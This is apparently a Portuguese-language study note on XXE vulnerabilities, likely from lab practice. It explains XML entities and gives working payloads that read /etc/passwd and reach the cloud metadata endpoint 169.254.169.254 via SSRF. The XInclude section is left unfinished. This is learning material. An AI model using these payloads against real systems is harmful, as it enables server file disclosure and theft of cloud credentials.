## XXE

XXE é uma vulnerabilidade que acontece quando uma aplicação processa documentos XML fornecidos por usuários e
permite que o interpretador XML (parser) resolva referências externas sem as restrições de segurança necessárias.

Isso pode permitir que dados externos sejam carregados pelo servidor, causando exposição de arquivos ou requisições inesperadas a outros sistemas.

### Oque é XML

XML é uma linguagem utilizada para organizar e transportar dados.

Imagine que um site tenha uma funcionalidade para consultar o estoque de um produto.

A aplicação pode enviar ao servidor:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>123</productId>
</stockCheck>
```

```xml
<?xml ... ?> -> Declara o documento XML

<stockCheck> -> Elemento principal

<productId> -> Campo que contém o identificador do produto

123 -> Valor enviado ao servidor
```

### O que são entidades XML

Uma entidade funciona como uma referência a um valor.

Exemplo:

```xml
<?xml version="1.0"?>
<!DOCTYPE mensagem [
    <!ENTITY nome "Ronaldinho">
]>
<mensagem>
    Ola, &nome;!
</mensagem>
```

O parser pode interpretar &nome; como o texto Ronaldinho.

Assim, o resultado lógico seria:

```xml
<mensagem>
    Ola, Ronaldinho!
</mensagem>
```

Isso é uma entidade interna, pois seu valor está declarado dentro do próprio XML.

## Vulnerabilidades 

### 1) XXE para leitura de arquivos (File Retrieval)

Essa vulnerabilidade permite que o parser XML carregue arquivos locais do servidor e,
em determinadas condições, exponha seu conteúdo na resposta da aplicação.

Exemplo:

<img width="1471" height="781" alt="{D4A2D79E-B269-4945-8066-3C9EDFCC5CA0}" src="https://github.com/user-attachments/assets/defef244-0f1d-4081-93ac-06177d8430e2" />

```xml
<?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><stockCheck>
      <productId>
          &xxe;
      </productId>
      <storeId>
          1
      </storeId>
    </stockCheck>
```

- DOCTYPE: introduz a definição do tipo de documento e sua DTD.
- ENTITY: declara uma entidade.
- xxe: nome escolhido para essa entidade.
- SYSTEM: indica que o conteúdo será obtido de um recurso externo.
- file:///etc/passwd: identifica um arquivo local.

### 2) XXE para SSRF (Server-Side Request Forgery)

Agora em vez de apontar para um arquivo, a referência externa aponta para uma URL.

<img width="1478" height="732" alt="{3E1D1D1D-AA14-402F-88BF-B1CB393DCB54}" src="https://github.com/user-attachments/assets/0c12ac59-baf8-429d-affe-f0142efb593b" />

```xml
<?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]><stockCheck>
    <productId>
        &xxe;
    </productId>
    <storeId>
        1
    </storeId>
  </stockCheck>
```
E agora explorando a sequencia de diretorios `http://169.254.169.254/latest/...` da API chegamos aos dados vulneraveis 
<img width="1474" height="663" alt="{5739D413-4A37-4D55-ABFA-8ED8EC02283E}" src="https://github.com/user-attachments/assets/c2e4d9f8-a818-4495-9ee8-ad714d9beec7" />

<img width="1473" height="775" alt="{B76B0B96-4879-4FBA-817A-0C8B3349B892}" src="https://github.com/user-attachments/assets/d0370f24-ee38-474a-990e-6c6c8abcf881" />

### 3) XInclude

<img width="1469" height="773" alt="{67207CD6-927D-421A-BFED-1B8C3013458E}" src="https://github.com/user-attachments/assets/9735e135-35c8-4dec-9e6a-966c364c2fcd" />

# Terminar amanhã de manhã
